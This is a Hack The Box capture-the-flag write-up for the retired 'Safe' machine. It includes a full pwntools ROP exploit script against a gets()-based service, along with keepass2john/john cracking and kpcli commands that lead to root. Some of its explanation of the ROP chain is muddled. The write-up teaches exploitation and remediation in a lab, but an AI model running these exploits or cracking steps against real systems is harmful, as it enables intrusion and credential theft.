# Hack The Box — Safe

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux
**Target IP:** 10.10.10.147
**Skills:** Binary download/analysis of a web-advertised network service, NX-aware stack buffer overflow exploitation via Return-Oriented Programming (ROP), KeePass database cracking with a combined master-password-and-keyfile scheme
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Safe centers on a genuine binary-exploitation exercise rather than a web vulnerability: the target website conveniently offers its own custom network service binary for download, which is reverse-engineered to find a classic stack buffer overflow using the unsafe `gets()` function. With NX enabled, direct shellcode injection isn't viable, so a small Return-Oriented Programming chain is built instead to call `system("/bin/sh")` directly using code already present in the binary. Privilege escalation involves no further exploit at all — just recognizing that a KeePass database sitting in the user's home directory is protected by both a password (crackable offline) and a required keyfile (one of several candidate images also sitting in the same directory), and trying combinations until the right pairing unlocks the stored root password.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | Apache 2.4.25 |
| 1337 | Unidentified custom service |

### Web enumeration
Port 80 shows only the default Debian Apache landing page, and directory brute-forcing turns up nothing. The page's **HTML source**, however, references a downloadable program, `myapp`, along with a comment noting it listens on port 1337 — directly explaining the otherwise-unidentified third open port:
```bash
wget http://safe.htb/myapp
```
Running it locally shows simple behavior: it prompts for a string and echoes it back. Connecting to the live service on port 1337 behaves identically:
```bash
nc safe.htb 1337
```
Sending an unusually long string crashes the live service — the first sign of a **buffer overflow**.

## Initial Access

**Technique: NX-aware stack buffer overflow via Return-Oriented Programming, calling `system("/bin/sh")`**

Checking the binary's protections:
```bash
checksec myapp
```
shows **NX (No-eXecute) enabled** — meaning the stack is marked non-executable, so even if shellcode could be placed there via the overflow, the CPU would refuse to execute it. This rules out the simplest classic buffer-overflow technique (jump to shellcode on the stack) and requires a **ROP (Return-Oriented Programming)** approach instead: rather than injecting new code, the exploit chains together small existing instruction sequences ("gadgets") already present in the binary, each ending in `ret`, to repurpose legitimate code for an attacker-chosen purpose — in this case, calling the binary's own `system()` function with a string we control.

Disassembling the binary (Ghidra/objdump) confirms the vulnerable input routine uses the unsafe C function **`gets()`** — which, unlike safer alternatives, performs no bounds checking whatsoever on how much data it reads into a fixed-size buffer, making a stack overflow trivially triggerable.

Finding the exact offset to the saved return address with a cyclic pattern in GDB/GEF:
```
pattern create
r
```
confirms **120 bytes** of input are needed before the saved **RIP** (return address) itself is overwritten (with the saved RBP sitting 8 bytes before that, at offset 112) — consistent with a 112-byte local buffer followed by the standard 8-byte saved base pointer on this 64-bit binary.

Checking the binary's defined functions:
```
info functions
```
reveals a function named **`test`**, and critically, the binary **statically links or otherwise includes a reference to `system()`** directly reachable via its PLT — an unusually convenient target deliberately left in place for this exercise, since normally an attacker would need to leak a libc address first to call `system()` reliably; here it's already at a known, fixed address.

Because this is a 64-bit binary, the first function argument must be passed in the **RDI** register per the System V AMD64 calling convention — but `/bin/sh` also needs to exist *somewhere in memory* for RDI to point to. Searching for a usable gadget:
```bash
ropper --file myapp
```
finds a gadget that **pops three registers (`r13`, `r14`, `r15`) and returns** — useful here not for directly satisfying the calling convention, but as a way to safely consume stack data that must be present for the ROP chain to proceed without extra corruption, letting the exploit stash the `/bin/sh` string on the stack itself (at a location whose address can then be computed/referenced) just ahead of the actual function-call gadgets.

The resulting exploit:
```python
#!/usr/bin/python
from pwn import *

elf = ELF("./myapp")
rop = ROP(elf)

POP_R13_R14_R15 = (rop.find_gadget(['pop r13', 'pop r14', 'pop r15', 'ret']))[0]
TEST = elf.symbols['test']
SYSTEM = elf.plt['system']

payload = ""
payload += "A" * 112
payload += "/bin/sh\x00"
payload += p64(POP_R13_R14_R15)
payload += p64(SYSTEM)
payload += "A" * 16
payload += p64(TEST)

p = remote("safe.htb", 1337)
p.sendline(payload)
p.sendline("\n")
p.interactive()
```
Here, 112 bytes of padding fill the buffer up to the saved RBP, the literal string `/bin/sh\x00` is placed immediately after (reusable later as a data pointer once its stack address is known/predictable), the three-register-pop gadget absorbs the next stack value cleanly before returning into `system()`, and `test`'s address is included as a benign follow-up return target to keep the process from immediately crashing after the call completes.

```bash
./exploit.py
```
This returns a shell as the service's user account.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: KeePass database protected by both a crackable master password and a required keyfile, recovered among several candidate images**

With SSH access secured (dropping an attacker-controlled public key into `authorized_keys` for a stable session), the user's home directory shows several `.JPG` files alongside `MyPasswords.kdbx` — a **KeePass** password database. KeePass databases can optionally require, in addition to (or instead of) a master password, a **keyfile** — an arbitrary file whose exact bytes form part of the encryption key, meaning the database is unopenable without possessing that specific file, even with the correct password.

`keepass2john` generates a crackable hash from the database, incorporating one of the candidate image files as the keyfile parameter:
```bash
keepass2john -k IMG_0547.JPG ./MyPasswords.kdbx > hash.txt
```
```bash
john --wordlist=./rockyou.txt ./hash.txt
```
This recovers the master password. With both pieces in hand — the cracked password and the correct image acting as keyfile (identified either by having guessed correctly on the first `keepass2john` attempt, or by trying each candidate image in turn until one produces a crackable/valid hash) — the database opens directly:
```bash
kpcli --key=IMG_0547.JPG --kdb=MyPasswords.kdbx
ls
show -f 0
```
The database contains the **root account's password** in plaintext. Using it directly:
```bash
su root
```
This returns a root shell.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Custom service binary exposed for download | The production network service's own executable was left downloadable from the public web server, giving attackers a free local copy for offline analysis | Never expose internal/custom service binaries for public download; if reverse engineering resistance matters, treat binary distribution as a disclosure risk in itself |
| Stack buffer overflow via `gets()` | The service used the inherently unsafe `gets()` function, which performs no bounds checking on input length | Never use `gets()`; use bounds-checked alternatives (`fgets()` with an explicit size limit) and compile with stack canaries enabled |
| `system()` reachable and callable via ROP with no further mitigation | NX was enabled, but no stack canary, no PIE/ASLR defeating the approach, and `system()` remained easily locatable, allowing a straightforward ROP chain | Enable stack canaries and full ASLR/PIE in addition to NX; avoid linking unnecessary dangerous functions like `system()` into network-facing services at all |
| Password-manager database left accessible, cracked offline | The KeePass master password was weak enough to be recovered via a standard wordlist attack | Use a long, high-entropy master password for any password-manager database, regardless of additional keyfile protection |

## Tools Used
- Nmap
- wget
- Ghidra / objdump (binary disassembly)
- GDB + GEF (pattern generation, offset discovery)
- checksec
- ropper (ROP gadget discovery)
- pwntools (exploit scripting)
- `keepass2john` + John the Ripper
- `kpcli`
